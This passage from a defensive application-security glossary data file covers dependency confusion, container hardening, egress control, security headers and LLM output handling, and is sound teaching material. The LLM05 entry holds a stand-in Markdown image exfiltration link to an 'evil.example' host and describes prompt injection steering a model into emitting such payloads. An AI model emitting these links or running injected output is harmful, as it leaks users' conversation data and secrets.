              { value: 1, display: "Mitigated", detail: "Dual-LLM / capability policy guards tool args.", state: "active" }
            ],
            [
              { value: 1, display: "Mitigated", detail: "Tamper-evident audit ledger per mutation.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Inbox event_id + delivery log persisted.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Immutable action ledger with actor + trace_id.", state: "active" }
            ],
            [
              { value: 1, display: "Mitigated", detail: "Ownership predicate + forced Postgres RLS.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Minimal 202 response; secrets vaulted.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Pre-filtered RAG ACLs + egress policy.", state: "active" }
            ],
            [
              { value: 1, display: "Mitigated", detail: "Token-bucket limits + 413 body caps.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Queue buffering + bounded concurrency.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Max step budget + per-tenant token quota.", state: "active" }
            ],
            [
              { value: 1, display: "Mitigated", detail: "Allowlisted DTO fields; server-only roles.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Non-root container + scoped OIDC role.", state: "active" },
              { value: 1, display: "Mitigated", detail: "Read-only tools + HITL gate for writes.", state: "active" }
            ]
          ],
          summaryReadout: { label: "Unmitigated STRIDE cells", value: "0 (all 18 mapped to controls)" }
        }
      ]
    }
  },
  {
    slug: "sbom-dependency-pinning-lockfiles",
    term: "Software supply chain security",
    aka: ["SBOM", "CycloneDX / SPDX", "lockfile integrity pinning", "SLSA build provenance"],
    domain: "security-appsec",
    short: "Pin transitive deps and CI actions by immutable digest, verify lockfiles in CI, and emit a build-time SBOM.",
    definition: "Modern applications depend heavily on transitive open-source dependencies, container base images, and CI actions. Without cryptographic lockfile pinning (`npm ci`, `uv sync --locked`, GitHub Actions pinned to 40-char commit SHAs, container images pinned to `@sha256:...`), a compromised upstream tag or silent minor release enters production unnoticed. Generating a build-time Software Bill of Materials (SBOM in CycloneDX or SPDX format) alongside signed SLSA build provenance records each artifact's components and build history so incident teams can check which deployments contain an affected component.",
    voiceLineage: {
      primaryVoice: "Bruce Schneier · Software Supply Chain",
      voiceId: "owasp-security-engineering",
      traditionNote: "Draws on software supply-chain security engineering that treats transitive packages, base images, and CI workflows as verifiable, attested build inputs."
    },
    typicalValues: [
      "Zero floating mutable tags in CI or Dockerfiles: pin Actions to full 40-char commit SHA and base images to `@sha256:` digest.",
      "Always install with frozen lockfile integrity checks (`npm ci`, `pnpm install --frozen-lockfile`, `pip install --require-hashes`).",
      "Emit CycloneDX or SPDX SBOM + SLSA provenance attestation on every release build and attach to the artifact registry."
    ],
    implementationNotes: [
      "Commit lockfiles and enforce frozen-lockfile installs in CI so builds fail if lockfile hashes do not match downloaded tarballs.",
      "Pin GitHub Actions and container base images to immutable digests (with automated Renovate/Dependabot PRs to keep them fresh cleanly).",
      "Generate the SBOM from the exact built artifact/lockfile during CI rather than guessing from `package.json` ranges.",
      "Verify upstream Sigstore/SLSA provenance attestations for high-risk packages and run automated CVE + license policy gates on PRs."
    ],
    antiPatterns: [
      "Running `npm install` or `pip install -r requirements.txt` without lockfile hashes in production CI/Docker builds.",
      "Pinning GitHub Actions to mutable version tags like `uses: vendor/action@v2`, which an attacker with repo access can retarget silently.",
      "Using `FROM node:20-alpine` or `:latest` without a `@sha256:` digest in production Dockerfiles.",
      "Ignoring transitive dependency graphs so a zero-day like Log4Shell requires days of manual repo grepping."
    ],
    triggerPhrases: [
      "generate sbom cyclonedx or spdx in ci",
      "pin github actions to commit sha",
      "npm ci vs npm install lockfile integrity",
      "pin docker base image by sha256 digest",
      "slsa provenance attestation for releases",
      "find vulnerable transitive dependencies fast"
    ],
    companionTerms: ["typosquatting-dependency-confusion", "mcp-server-supply-chain-pinning"],
    relatedTerms: ["container-least-privilege-non-root", "secret-scanning-pre-commit-vaulting", "prototype-pollution-null-prototype", "immutable-infrastructure-declarative-iac"],
    promptRule: "Enforce frozen lockfile hash installs, pin CI actions and container base images to immutable SHAs/digests, and emit a build-time SBOM with provenance.",
    promptAvoid: "mutable :latest/@v2 tags in CI/Docker, unpinned package installs in builds, or omitting transitive SBOM inventory.",
    demoConfig: {
      archetype: "tree-hierarchy-split",
      caption: "Build artifact supply-chain tree: unpinned floating ranges vs. digest-pinned lockfile, base image, CI actions, and SBOM.",
      modes: [
        {
          id: "digest-pinned",
          label: "Digest-pinned + CycloneDX SBOM",
          rollup: "none",
          root: {
            label: "api-service@sha256:9f82... (SLSA L3 signed)",
            value: "Traceable",
            children: [
              {
                label: "Base image: distroless/nodejs22@sha256:4a1c...",
                value: "Immutable digest",
                badge: "verified",
                children: [
                  { label: "CI workflow: actions/checkout@b4ffde65...", value: "40-char SHA" }
                ]
              },
              {
                label: "Lockfile: package-lock.json (npm ci --ignore-scripts)",
                value: "SHA-512 integrity",
                badge: "SBOM emitted",
                children: [
                  { label: "Direct + 142 transitive pkgs indexed", value: "Indexed for CVE checks" }
                ]
              }
            ]
          },
          reconciliationNote: "The listed inputs are pinned by hash. The CycloneDX SBOM inventories components, and signed provenance traces the build."
        },
        {
          id: "floating-unpinned",
          label: "Floating tags & unpinned installs",
          rollup: "none",
          root: {
            label: "api-service:latest (unsigned)",
            value: "Unpinned inputs",
            children: [
              {
                label: "Base image: node:20 (mutable tag)",
                value: "Drifts silently",
                badge: "unpinned",
                children: [
                  { label: "CI workflow: thirdparty/deploy@v1", value: "Mutable tag" }
                ]
              },
              {
                label: "npm install with ^ ranges (no lockfile check)",
                value: "Unverified tarball",
                badge: "opaque",
                children: [
                  { label: "Transitive tree unknown at incident time", value: "No SBOM" }
                ]
              }
            ]
          },
          reconciliationNote: "Mutable tags and floating semver ranges let a compromised upstream release enter production silently with no inventory to trace it."
        }
      ]
    }
  },
  {
    slug: "typosquatting-dependency-confusion",
    term: "Typosquatting & dependency confusion defense",
    aka: ["dependency confusion", "typosquatting", "namespace squatting", "postinstall script hijack"],
    domain: "security-appsec",
    short: "Scope private packages, pin registry routing, and disable install scripts so public lookalikes never execute.",
    definition: "Typosquatting publishes malicious packages under near-miss spellings of popular libraries (`reqeusts`, `lodahs`), while dependency confusion registers an organization's internal package name on public npm or PyPI with a higher version number (e.g., `99.0.0`) so misconfigured installers prefer the attacker's public package over the private registry. Once fetched, malicious `postinstall` or `setup.py` hooks immediately execute with developer or CI privileges to exfiltrate environment secrets and cloud tokens. Defense uses reserved scoped namespaces (`@myorg/...`), explicit registry routing per scope, lockfile hash verification, and `--ignore-scripts` in CI.",
    voiceLineage: {
      primaryVoice: "OWASP · Software Supply Chain Security",
      voiceId: "owasp-security-engineering",
      traditionNote: "Reflects OWASP supply-chain lessons from real-world dependency confusion and typosquatting campaigns targeting developer laptops and CI runners."
    },
    typicalValues: [
      "Reserve your org scope on public registries (`@company/*` on npm) or use a single private proxy registry with explicit upstream priority.",
      "Run `npm ci --ignore-scripts` (or allowlist explicit native-build packages) in CI and build containers.",
      "Enforce a 24–72 hour cooldown (`minimumReleaseAge`) on newly published third-party package versions where supported."
    ],
    implementationNotes: [
      "Scope all internal npm packages under an organization-owned `@org/` prefix and bind `@org:registry=https://private.registry/...` in `.npmrc`.",
      "For Python/PyPI, avoid `--extra-index-url` (which merges public and private indexes and prefers higher versions); use a single curated private proxy (`--index-url`) with explicit package allowlists.",
      "Disable arbitrary lifecycle scripts (`ignore-scripts=true`) by default, allowing native builds only for explicitly reviewed packages.",
      "Restrict CI egress networks so even a compromised dependency cannot POST environment variables to an arbitrary attacker host."
    ],
    antiPatterns: [
      "Using `pip install --extra-index-url https://internal.pypi/simple` with unscoped internal package names, which silently pulls a higher-versioned attacker package from public PyPI.",
      "Allowing every npm dependency to run arbitrary `preinstall`/`postinstall` shell scripts on CI runners holding deploy secrets.",
      "Installing packages from memory or LLM suggestions without verifying exact spelling, weekly downloads, and maintainer history (slopsquatting).",
      "Publishing internal package names in public client JS bundles or error messages without claiming those names or scoping them privately."
    ],
    triggerPhrases: [
      "pip extra-index-url dependency confusion",
      "npm private package hijacked by public registry",
      "block malicious postinstall scripts in ci",
      "typosquatting and ai slopsquatting package defense",
      "scope internal packages in npmrc",
      "supply chain attack exfiltrates ci env vars"
    ],
    companionTerms: ["sbom-dependency-pinning-lockfiles", "mcp-server-supply-chain-pinning"],
    relatedTerms: ["secret-scanning-pre-commit-vaulting", "egress-firewall-metadata-imds-v2", "container-least-privilege-non-root", "service-account-oidc-workload-identity"],
    promptRule: "Scope private packages with explicit registry routing (never pip --extra-index-url), disable install lifecycle scripts by default, and block unauthorized CI egress.",
    promptAvoid: "pip --extra-index-url for private packages, unscoped internal names, and unrestricted postinstall script execution in CI.",
    demoConfig: {
      archetype: "dag-pipeline-flow",
      caption: "CI build resolving internal package `acme-auth-utils`: `--extra-index-url` confusion attack vs. scoped private registry + disabled install scripts.",
      nodes: [
        { id: "ci", label: "CI build install step", layer: "Runner" },
        { id: "resolver", label: "Registry scope router", layer: "Package Mgr" },
        { id: "verify", label: "Lockfile SHA verification", layer: "Integrity" },
        { id: "scripts", label: "Install lifecycle hook gate", layer: "Execution" },
        { id: "egress", label: "CI egress firewall", layer: "Network" }
      ],
      edges: [
        { from: "ci", to: "resolver" },
        { from: "resolver", to: "verify" },
        { from: "verify", to: "scripts" },
        { from: "scripts", to: "egress" }
      ],
      scenarios: [
        {
          id: "confusion-hit",
          label: "Unscoped name + --extra-index-url + scripts enabled",
          nodeStates: { ci: "healthy", resolver: "failed", verify: "skipped", scripts: "failed", egress: "failed" },
          summaryMetric: { label: "Outcome", value: "Public v99.0.0 installed; CI secrets exfiltrated" },
          explanation: "The installer sees v99.0.0 on the public index, prefers it over private v1.4.2, executes its postinstall hook, and posts CI env secrets out to an attacker host."
        },
        {
          id: "scoped-hardened",
          label: "Scoped private proxy + frozen lockfile + --ignore-scripts",
          nodeStates: { ci: "healthy", resolver: "healthy", verify: "healthy", scripts: "healthy", egress: "healthy" },
          summaryMetric: { label: "Outcome", value: "Private v1.4.2 verified; attack blocked at 4 layers" },
          explanation: "Scoped registry routing resolves only from the private artifact proxy, lockfile hashes reject substitutions, install scripts are disabled, and egress blocks unknown hosts."
        }
      ]
    }
  },
  {
    slug: "container-least-privilege-non-root",
    term: "Container hardening",
    aka: ["non-root container", "Kubernetes SecurityContext", "readOnlyRootFilesystem", "Linux capability dropping"],
    domain: "security-appsec",
    short: "Run containers as non-root with all Linux capabilities dropped, read-only rootfs, and seccomp enabled.",
    definition: "Containers share the host Linux kernel, so running a container as UID 0 (root) with default capabilities, writable filesystem, or privileged mode increases the risk that an application-level RCE leads to host compromise or persistent tampering. Least-privilege container hardening starts with a minimal distroless or slim base image, drops every Linux capability (`ALL`), sets `runAsNonRoot: true` and `allowPrivilegeEscalation: false`, mounts the root filesystem read-only (with tiny `tmpfs` mounts for scratch paths), and enforces the `RuntimeDefault` seccomp profile. Configure Pod Security Admission to enforce `restricted` in each namespace. Check minimal images and read-only root filesystems separately.",
    voiceLineage: {
      primaryVoice: "OWASP · Cloud-Native Container Hardening",
      voiceId: "owasp-security-engineering",
      traditionNote: "Aligns with OWASP Docker/Kubernetes Security Cheat Sheets and the Kubernetes Restricted Pod Security Standard for minimizing container escape blast radius."
    },
    typicalValues: [
      "SecurityContext: `runAsNonRoot: true`, `runAsUser: 10001`, `readOnlyRootFilesystem: true`, `allowPrivilegeEscalation: false`.",
      "`capabilities: { drop: ['ALL'] }` (add back `NET_BIND_SERVICE` only if binding < 1024, or simply bind port 8080).",
      "Enforce Kubernetes Pod Security Admission `restricted` profile and `seccompProfile: { type: RuntimeDefault }`."
    ],
    implementationNotes: [
      "Create an unprivileged user (`USER 10001:10001`) in the Dockerfile and bind the app to an unprivileged port like 8080 so zero Linux capabilities are needed.",
      "Use multi-stage builds and distroless/minimal runtime images with no shell (`/bin/sh`), curl, or package manager present at runtime.",
      "Mount `/tmp` as a size-capped `emptyDir` (`medium: Memory`) while keeping the container root filesystem read-only.",
      "Never mount `/var/run/docker.sock`, host `/` paths, or `privileged: true` into application containers, and set `automountServiceAccountToken: false` when pods do not call the Kubernetes API."
    ],
    antiPatterns: [
      "Omitting `USER` in a Dockerfile so the Node/Python process runs as root (UID 0) inside every production pod.",
      "Mounting `/var/run/docker.sock` or setting `privileged: true` to work around build or logging issues, granting full root on the host node.",
      "Leaving `readOnlyRootFilesystem: false`, allowing an RCE attacker to drop binaries or overwrite app code in place.",
      "Using full Ubuntu/Debian dev images containing compilers, shells, and network scanners in production."
    ],
    triggerPhrases: [
      "harden dockerfile and kubernetes securitycontext",
      "run container as non root user",
      "drop all linux capabilities seccomp runtime default",
      "readonlyrootfilesystem with tmpfs scratch volume",
      "kubernetes restricted pod security standard",
      "risk of mounting docker.sock or privileged container"
    ],
    companionTerms: ["egress-firewall-metadata-imds-v2", "sbom-dependency-pinning-lockfiles"],
    relatedTerms: ["command-injection-argv-isolation", "path-traversal-canonical-root", "kubernetes-requests-limits-oomkill", "sandbox-filesystem-network-egress"],
    promptRule: "Build minimal multi-stage non-root images, enforce runAsNonRoot, readOnlyRootFilesystem, allowPrivilegeEscalation=false, drop ALL capabilities, and apply seccomp RuntimeDefault.",
    promptAvoid: "root container processes, privileged: true, mounted docker.sock, writable root filesystems, and unnecessary service-account token mounts.",
    demoConfig: {
      archetype: "schema-contract-validator",
      caption: "Custom admission checks covering selected Restricted controls plus a read-only root filesystem.",
      baselineSchema: [
        { field: "runAsNonRoot", type: "boolean", required: true, constraint: "true" },
        { field: "allowPrivilegeEscalation", type: "boolean", required: true, constraint: "false" },
        { field: "capabilities.drop", type: "array", required: true, constraint: "['ALL']" },
        { field: "readOnlyRootFilesystem", type: "boolean", required: true, constraint: "true" },
        { field: "seccompProfile.type", type: "enum", required: true, constraint: "RuntimeDefault or Localhost" }
      ],
      mutations: [
        {
          id: "restricted-pss",
          label: "Distroless non-root + drop ALL + readOnlyRootFS + seccomp",
          diffSummary: "Passes these Restricted checks and the read-only root filesystem check",
          severity: "compatible",
          failingChecks: [],
          downstreamImpact: "A read-only root filesystem protects image binaries. Privilege restrictions and seccomp limit what compromised code can do."
        },
        {
          id: "default-root",
          label: "Default Dockerfile (UID 0, writable FS, default caps)",
          diffSummary: "~ runAsNonRoot: false, readOnlyRootFilesystem: false",
          severity: "breaking",
          failingChecks: ["process runs as UID 0 inside container", "writable root filesystem permits binary drops", "Linux capabilities not dropped"],
          downstreamImpact: "Expands blast radius of any RCE or path-traversal bug toward container breakout and persistent tampering."
        },
        {
          id: "privileged-sock",
          label: "privileged: true or host /var/run/docker.sock mount",
          diffSummary: "~ privileged: true",
          severity: "breaking",
          failingChecks: ["full host device & kernel access", "trivial container escape to node root"],
          downstreamImpact: "Compromising one pod can expose the host node and other tenant containers on it."
        }
      ]
    }
  },
  {
    slug: "egress-firewall-metadata-imds-v2",
    term: "Egress firewalling & cloud IMDSv2 enforcement",
    aka: ["egress firewall", "default-deny egress", "IMDSv2 hop limit", "cloud metadata SSRF defense"],
    domain: "security-appsec",
    short: "Enforce default-deny workload egress and require IMDSv2 (hop limit 1) to reduce data leaks and cloud credential theft.",
    definition: "Cloud compromises can escalate after initial entry when workloads have unrestricted outbound internet access and can query the link-local instance metadata service (`169.254.169.254`) with a single unauthenticated HTTP GET (IMDSv1) to steal IAM role credentials. Enforcing IMDSv2 requires a session-token PUT request with a custom header (`X-aws-ec2-metadata-token-ttl-seconds`) and setting `http_put_response_hop_limit = 1` limits the token response to one network hop, so containers an extra hop from the host generally can't receive it. Explicitly block metadata access for workloads that don't need it. Pairing IMDSv2 with default-deny egress NetworkPolicies and an explicit domain/IP allowlist proxy helps limit both SSRF pivots and post-exploitation data exfiltration.",
    voiceLineage: {
      primaryVoice: "OWASP · Cloud Perimeter & SSRF Hardening",
      voiceId: "owasp-security-engineering",
      traditionNote: "Follows defense-in-depth cloud architecture assuming an app bug or SSRF will occur and starving it of metadata tokens and outbound exfiltration paths."
    },
    typicalValues: [
      "AWS EC2: `http_tokens = required` (IMDSv2 only) and `http_put_response_hop_limit = 1` for containerized hosts (use IRSA/Pod Identity instead).",
      "Kubernetes NetworkPolicy: default-deny all egress except cluster DNS (UDP/TCP 53) and explicitly allowlisted internal/partner endpoints.",
      "Deny access to RFC1918, loopback, and link-local `169.254.0.0/16` from any workload that fetches external URLs, except the metadata address for GKE Workload Identity pods."
    ],
    implementationNotes: [
      "Enforce IMDSv2-only via cloud organization SCPs / IaC defaults and block IMDS access for EKS pods that use IRSA / Pod Identity. Don't block it for GKE Workload Identity pods, which get credentials at that address.",
      "Deploy default-deny egress policies at the VPC security group and Kubernetes NetworkPolicy layers, routing approved outbound traffic through an inspecting egress proxy.",
      "Log and alert on every blocked egress connection attempt — a sudden outbound call from a backend worker to an unknown IP is a high-signal compromise indicator.",
      "Ensure DNS egress itself is restricted to the internal resolver so attackers cannot use direct UDP/53 DNS tunneling to bypass HTTP proxies."
    ],
    antiPatterns: [
      "Allowing `0.0.0.0/0` outbound egress on every production security group by default.",
      "Leaving IMDSv1 optional (`http_tokens = optional`) or setting `hop_limit = 2` on EC2 nodes running untrusted containers.",
      "Blocking `169.254.169.254` only in application string checks while leaving network-level access open to SSRF or compromised dependencies.",
      "Permitting direct outbound DNS to arbitrary resolvers (`8.8.8.8`), enabling silent DNS exfiltration."
    ],
    triggerPhrases: [
      "enforce imdsv2 hop limit 1 on ec2",
      "block 169.254.169.254 metadata ssrf",
      "default deny egress kubernetes networkpolicy",
      "prevent compromised container data exfiltration",
      "outbound egress proxy allowlist in vpc",
      "aws metadata credential theft via ssrf"
    ],
    companionTerms: ["service-account-oidc-workload-identity", "container-least-privilege-non-root"],
    relatedTerms: ["ssrf-egress-allowlist-defense", "typosquatting-dependency-confusion", "sandbox-filesystem-network-egress", "zero-trust-least-privilege"],
    promptRule: "Require IMDSv2 with hop limit 1, block IMDS for pods that don't need it, and enforce default-deny egress with explicit allowlists and blocked-egress alerts.",
    promptAvoid: "0.0.0.0/0 unrestricted workload egress, optional IMDSv1, hop_limit > 1 on container nodes, or app-only metadata IP filters.",
    demoConfig: {
      archetype: "matrix-grid-explorer",
      caption: "Outbound traffic reachability from a compromised worker pod across four destination zones under open egress vs. default-deny + IMDSv2.",
      rowLabels: ["169.254.169.254 (Cloud IMDS)", "Internal VPC Admin DB", "Unknown Attacker C2 Host", "Allowlisted Stripe API"],
      colLabels: ["Network Reachable", "Cred Theft / Exfil", "Alert Emitted"],
      colorScale: "status",
      modes: [
        {
          id: "open-egress",
          label: "Default 0.0.0.0/0 egress + IMDSv1",
          cells: [
            [
              { value: 0, display: "Allowed", detail: "Simple GET returns node IAM credentials.", state: "warn" },
              { value: 0, display: "High Risk", detail: "Attacker pivots into S3/KMS with node role.", state: "warn" },
              { value: 0, display: "Silent", detail: "No egress anomaly logged.", state: "warn" }
            ],
            [
              { value: 0, display: "Allowed", detail: "Flat VPC lets worker probe internal ports.", state: "warn" },
              { value: 0, display: "High Risk", detail: "Lateral movement across internal services.", state: "warn" },
              { value: 0, display: "Silent", detail: "Unmonitored east-west traffic.", state: "warn" }
            ],
            [
              { value: 0, display: "Allowed", detail: "Arbitrary outbound HTTPS/DNS permitted.", state: "warn" },
              { value: 0, display: "High Risk", detail: "Database dump exfiltrated cleanly.", state: "warn" },
              { value: 0, display: "Silent", detail: "Blends into open outbound traffic.", state: "warn" }
            ],
            [
              { value: 1, display: "Allowed", detail: "Legitimate partner API works.", state: "active" },
              { value: 1, display: "Normal", detail: "Expected business traffic.", state: "active" },
              { value: 1, display: "Logged", detail: "Normal request logs.", state: "active" }
            ]
          ],
          summaryReadout: { label: "Blocked attack paths", value: "0 of 3" }
        },
        {
          id: "default-deny-imdsv2",
          label: "Default-deny egress + IMDS block + IMDSv2 (hop=1)",
          cells: [
            [
              { value: 1, display: "Blocked", detail: "An explicit egress rule blocks IMDS access. The pod uses scoped IRSA.", state: "active" },
              { value: 1, display: "Denied", detail: "The pod cannot retrieve node credentials from IMDS.", state: "active" },
              { value: 1, display: "High Alert", detail: "Metadata probe triggers immediate SIEM alert.", state: "active" }
            ],
            [
              { value: 1, display: "Blocked", detail: "NetworkPolicy allows only explicit service peers.", state: "active" },
              { value: 1, display: "Denied", detail: "Lateral scan fails at L3/L4.", state: "active" },
              { value: 1, display: "High Alert", detail: "Denied east-west flow logged.", state: "active" }
            ],
            [
              { value: 1, display: "Blocked", detail: "Egress proxy rejects non-allowlisted domains.", state: "active" },
              { value: 1, display: "Denied", detail: "Exfiltration & reverse shell cut off.", state: "active" },
              { value: 1, display: "High Alert", detail: "Blocked egress signals active compromise.", state: "active" }
            ],
            [
              { value: 1, display: "Allowed", detail: "Explicitly allowlisted on egress proxy.", state: "active" },
              { value: 1, display: "Scoped", detail: "Only authorized partner endpoint reachable.", state: "active" },
              { value: 1, display: "Logged", detail: "Audited egress proxy telemetry.", state: "active" }
            ]
          ],
          summaryReadout: { label: "Blocked attack paths", value: "3 of 3 contained & alerted" }
        }
      ]
    }
  },
  {
    slug: "security-headers-defense-in-depth",
    term: "HTTP security headers",
    aka: ["X-Content-Type-Options nosniff", "Referrer-Policy", "COOP COEP Permissions-Policy"],
    domain: "security-appsec",
    short: "Set CSP, HSTS, nosniff, Referrer-Policy, Permissions-Policy, and COOP globally to close whole browser bug classes.",
    definition: "HTTP security response headers instruct browsers to activate built-in isolation and defensive checks across every document and API response, turning single-layer application bugs into non-exploitable failures. A baseline defense-in-depth header profile combines Content-Security-Policy (script nonces + `frame-ancestors 'none'`), `Strict-Transport-Security`, `X-Content-Type-Options: nosniff` (stopping MIME-confusion script execution), `Referrer-Policy: strict-origin-when-cross-origin` (preventing sensitive URL paths/tokens from leaking to third parties), `Permissions-Policy` (disabling unused sensors), and `Cross-Origin-Opener-Policy: same-origin` (isolating browsing contexts from cross-origin window leaks). Configuring headers centrally at the edge or middleware — and verifying them with automated integration tests — prevents new routes from shipping unprotected.",
    voiceLineage: {
      primaryVoice: "Troy Hunt · Web Security Hardening",
      voiceId: "owasp-security-engineering",
      traditionNote: "Draws on Scott Helme and Troy Hunt's browser-hardening practice using declarative HTTP response headers to shrink client-side exploit surface globally."
    },
    typicalValues: [
      "`X-Content-Type-Options: nosniff` and `Referrer-Policy: strict-origin-when-cross-origin` on every response.",
      "`Cross-Origin-Opener-Policy: same-origin` and `Permissions-Policy: camera=(), microphone=(), geolocation=()`.",
      "Strict `Content-Security-Policy` with nonces/hashes (avoiding `unsafe-inline`/`unsafe-eval`) + `Strict-Transport-Security`."
    ],
    implementationNotes: [
      "Emit the baseline header set at the reverse proxy, CDN, or root middleware so HTML pages, error responses, and static assets are all covered consistently.",
      "Roll out strict CSP first in `Content-Security-Policy-Report-Only` mode with a reporting endpoint to catch legitimate inline scripts before enforcing.",
      "Do not emit the obsolete `X-XSS-Protection` header (or set `0`), as modern browsers deprecated it and legacy XSS auditors introduced cross-origin information leaks.",
      "Add an automated CI test asserting every required security header is present on key HTML and API routes."
    ],
    antiPatterns: [
      "Shipping `Content-Security-Policy: default-src * 'unsafe-inline' 'unsafe-eval'` just to pass a scanner checklist, providing zero real XSS mitigation.",
      "Serving user-uploaded files from the main application origin without `X-Content-Type-Options: nosniff` and `Content-Disposition: attachment`.",
      "Leaving `Referrer-Policy` unset on apps with sensitive reset tokens or customer IDs in URLs.",
      "Configuring headers only on the landing page while forgetting `/api`, error pages, and auth callbacks."
    ],
    triggerPhrases: [
      "recommended http security headers checklist",
      "x-content-type-options nosniff mime sniffing",
      "referrer-policy leaks reset token url",
      "cross-origin-opener-policy coop and permissions-policy",
      "csp unsafe-inline breaks xss protection",
      "why is x-xss-protection deprecated"
    ],
    companionTerms: ["clickjacking-frame-ancestors-csp", "tls-certificate-pinning-hsts"],
    relatedTerms: ["cors-preflight-origin-allowlist", "csrf-samesite-origin-checks", "xss-csp-trusted-types-sanitization", "stride-threat-modeling"],
    promptRule: "Emit CSP (nonce/strict-dynamic + frame-ancestors), HSTS, X-Content-Type-Options: nosniff, Referrer-Policy, Permissions-Policy, and COOP globally and test them in CI.",
    promptAvoid: "CSP with unsafe-inline/unsafe-eval, serving user uploads on the main origin without nosniff, or relying on deprecated X-XSS-Protection.",
    demoConfig: {
      archetype: "matrix-grid-explorer",
      caption: "Browser attack-class coverage across four threat vectors comparing default framework responses against a hardened global header profile.",
      rowLabels: ["XSS / Injected Script", "MIME Confusion Upload", "Cross-Origin URL Leak", "Clickjacking / Window Leak"],
      colLabels: ["Header Control", "Browser Enforcement", "Residual Risk"],
      colorScale: "status",
      modes: [
        {
          id: "missing-headers",
          label: "Default missing / weak headers",
          cells: [
            [
              { value: 0, display: "unsafe-inline", detail: "Permissive CSP allows any injected inline script.", state: "warn" },
              { value: 0, display: "None", detail: "Browser executes attacker payload.", state: "warn" },
              { value: 0, display: "High", detail: "Single DOM bug compromises session.", state: "warn" }
            ],
            [
              { value: 0, display: "No nosniff", detail: "Browser sniffs HTML/JS inside uploaded text/image.", state: "warn" },
              { value: 0, display: "Sniffed", detail: "Stored XSS via user file upload.", state: "warn" },
              { value: 0, display: "High", detail: "Upload becomes executable script.", state: "warn" }
            ],
            [
              { value: 0, display: "Default/Full", detail: "Sensitive path/query leaked in Referer header.", state: "warn" },
              { value: 0, display: "Sent", detail: "Third-party links receive full URL.", state: "warn" },
              { value: 0, display: "Medium", detail: "Exposes private IDs or invite tokens.", state: "warn" }
            ],
            [
              { value: 0, display: "None", detail: "No frame-ancestors or COOP set.", state: "warn" },
              { value: 0, display: "Exposed", detail: "Framable and cross-origin opener retained.", state: "warn" },
              { value: 0, display: "High", detail: "Clickjacking & XS-Leak surface open.", state: "warn" }
            ]
          ],
          summaryReadout: { label: "Browser defense layers active", value: "0 of 4" }
        },
        {
          id: "hardened-profile",
          label: "Hardened global header profile",
          cells: [
            [
              { value: 1, display: "Nonce CSP", detail: "script-src 'nonce-...' 'strict-dynamic'; object-src 'none'.", state: "active" },
              { value: 1, display: "Blocked", detail: "Injected inline scripts refused by browser.", state: "active" },
              { value: 1, display: "Low", detail: "Strong second line behind output encoding.", state: "active" }
            ],
            [
              { value: 1, display: "nosniff", detail: "X-Content-Type-Options: nosniff + sandbox origin.", state: "active" },
              { value: 1, display: "Strict MIME", detail: "Browser obeys declared Content-Type only.", state: "active" },
              { value: 1, display: "Low", detail: "MIME-sniffing XSS eliminated.", state: "active" }
            ],
            [
              { value: 1, display: "strict-origin", detail: "Referrer-Policy: strict-origin-when-cross-origin.", state: "active" },
              { value: 1, display: "Stripped", detail: "Cross-origin requests receive origin only, no path/query.", state: "active" },
              { value: 1, display: "Low", detail: "Private paths stay private.", state: "active" }
            ],
            [
              { value: 1, display: "CSP + COOP", detail: "frame-ancestors 'none' + COOP: same-origin + HSTS.", state: "active" },
              { value: 1, display: "Isolated", detail: "No framing; isolated browsing context group.", state: "active" },
              { value: 1, display: "Low", detail: "Closes clickjacking & window XS-Leaks.", state: "active" }
            ]
          ],
          summaryReadout: { label: "Browser defense layers active", value: "4 of 4 enforced globally" }
        }
      ]
    }
  },
  {
    slug: "llm-output-sink-sanitization",
    term: "Improper output handling",
    aka: ["OWASP LLM05", "LLM output sanitization", "AI-to-sink injection"],
    domain: "security-appsec",
    short: "Treat every LLM response as untrusted input and apply context-specific encoding or validation at each downstream sink.",
    definition: "Improper Output Handling (OWASP LLM05) happens when an application passes raw language-model output directly into a downstream interpreter — HTML DOM (`dangerouslySetInnerHTML`), Markdown renderers, SQL statements, shell commands, URL redirects, or `eval()` — assuming model text is safe because the prompt was trusted. An attacker who triggers indirect prompt injection or crafts inputs can steer the model into emitting XSS payloads, Markdown image exfiltration links, SQL injection fragments, or shell metacharacters. Defense treats LLM output identically to untrusted user input: validate against strict schemas and apply sink-specific encoding, parameterization, or sanitization (DOMPurify, parameterized queries, `shell=false` argv, URL scheme allowlists) right at the sink.",
    voiceLineage: {
      primaryVoice: "OWASP · LLM Application Security",
      voiceId: "owasp-security-engineering",
      traditionNote: "Directly reflects OWASP Top 10 for LLM Applications (LLM05 Improper Output Handling), bridging classic sink-level AppSec defenses with generative AI outputs."
    },
    typicalValues: [
      "HTML/Markdown sink: sanitize with DOMPurify (forbidding raw HTML, `javascript:` links, and untrusted external `<img>` origins).",
      "Database sink: bind LLM-extracted values exclusively as SQL parameters, or restrict text-to-SQL to a read-only AST-validated role.",
      "Code/shell sink: zero `eval()`/`exec()` on host; execute generated code only inside an ephemeral, network-isolated sandbox."
    ],
    implementationNotes: [
      "Render LLM output as plain text by default; when Markdown formatting is needed, disable raw HTML passthrough, block `javascript:`/`data:` URLs, and strip or proxy external images.",
      "Never interpolate LLM-generated strings into SQL, shell commands, template engines, or file paths; pass them through parameterized APIs and allowlists.",
      "For text-to-SQL or generated code features, validate SQL with a read-only parser/allowlist, run under a read-only least-privilege DB role with RLS and statement timeouts, and sandbox code execution.",
      "Apply strict CSP (`script-src 'nonce-...'`, restrictive `img-src`) as defense in depth so even a sanitizer bypass cannot execute scripts or beacon secrets."
    ],
    antiPatterns: [
      "Passing LLM Markdown/HTML output directly into `innerHTML` or `dangerouslySetInnerHTML` without DOMPurify.",
      "Rendering model-generated Markdown images (`![x](https://evil.example/leak?secret=...)`) that silently exfiltrate conversation data when the browser loads them.",
      "Executing LLM-generated SQL directly against a read-write application database connection.",
      "Calling `eval()` or `subprocess.run(llm_cmd, shell=True)` on the host server to run model-suggested commands."
    ],
    triggerPhrases: [
      "sanitize llm markdown output against xss",
      "owasp llm05 improper output handling",
      "markdown image exfiltration from chat ui",
      "safely execute llm generated sql queries",
      "treat model output as untrusted user input",
      "llm output injected into dangerouslySetInnerHTML"
    ],
    companionTerms: ["parameterized-queries-sql-injection", "prompt-injection-boundaries"],
